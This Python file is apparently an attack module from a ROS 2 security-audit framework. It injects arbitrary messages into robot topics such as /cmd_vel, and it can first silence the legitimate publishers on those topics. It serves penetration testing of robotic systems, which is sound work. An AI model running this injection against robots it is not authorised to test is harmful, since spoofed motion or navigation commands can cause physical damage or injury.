"""
ROS 2 message injection module.
Publish messages of a type available on the worker to a topic using rclpy.
"""
from __future__ import annotations

import os
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    TargetParams,
    build_inject_result,
    run_publish_loop,
    suppress_ros2_publishers,
    validate_message_type,
)

CRITICAL_TOPICS = {"/cmd_vel", "/cmd_vel_stamped", "/move_base_simple/goal", "/initialpose"}


class ROS2InjectModule(AttackModule):
    MODULE_NAME = "ros2_inject"
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 10
    DESCRIPTION = "Publish messages of installed types to ROS 2 topics; does not confirm permissions or remote receipt."
    REQUIRED_PARAMS = ["topic", "message_type"]
    OPTIONAL_PARAMS = ["message_payload", "duration_seconds", "suppress_legit_publisher"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.topic:
            raise ValueError("Required parameter 'topic'")
        # ROS 2 supports the /msg/ infix in type names (e.g. pkg/msg/Type).
        validate_message_type(params.message_type, allow_msg_infix=True)

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rclpy
        from rosidl_runtime_py.utilities import get_message
        from rosidl_runtime_py.set_message import set_message_fields

        os.environ["ROS_DOMAIN_ID"] = str(params.ros_domain_id)

        self.log.info(f"Starting injection on {params.topic} (type: {params.message_type})")
        self.log.info(f"Payload: {params.message_payload}")

        suppress_results = None
        if params.suppress_legit_publisher:
            self.log.warning(f"Silencing legitimate publisher(s) on {params.topic} before injection (opt-in)")
            env = {**os.environ, "ROS_DOMAIN_ID": str(params.ros_domain_id)}
            suppress_results = suppress_ros2_publishers([params.topic], env)
            for node, outcome in suppress_results.items():
                self.log.info(f"suppress: {node} → {outcome}")

        # Normalize "pkg/Type" → "pkg/msg/Type"
        parts = params.message_type.split("/")
        if len(parts) == 2:
            msg_type_str = f"{parts[0]}/msg/{parts[1]}"
        else:
            msg_type_str = params.message_type

        rclpy.init()
        node = rclpy.create_node("rosario_injector")

        try:
            msg_class = get_message(msg_type_str)
            msg = msg_class()

            if params.message_payload:
                set_message_fields(msg, params.message_payload)

            pub = node.create_publisher(msg_class, params.topic, 10)

            # DDS discovery is asynchronous. A short publication window can
            # otherwise end before matching readers become visible, producing
            # a false "no subscribers" result. Give discovery a bounded window
            # before starting the requested publish duration.
            discovery_deadline = time.monotonic() + 3.0
            while pub.get_subscription_count() == 0 and time.monotonic() < discovery_deadline:
                rclpy.spin_once(node, timeout_sec=0.1)
            self.log.info(
                f"Initial discovery: detected {pub.get_subscription_count()} subscriber(s)"
            )

            self.log.info(f"Publishing for {params.duration_seconds}s...")
            # Publish loop with progress (shared helper); the worker only
            # provided by the rclpy adapter (publish the message, count subscribers).
            count, max_subs = run_publish_loop(
                self.log,
                params.duration_seconds,
                lambda: pub.publish(msg),
                pub.get_subscription_count,
            )
        finally:
            node.destroy_node()
            rclpy.shutdown()

        self.log.success(f"Injection complete: {count} messages, {max_subs} max subscribers.")

        return build_inject_result(
            module_name=self.MODULE_NAME,
            session_id=params.audit_session_id,
            topic=params.topic,
            message_type=params.message_type,
            message_payload=params.message_payload,
            count=count,
            max_subs=max_subs,
            critical_topics=CRITICAL_TOPICS,
            suppress_results=suppress_results,
        )
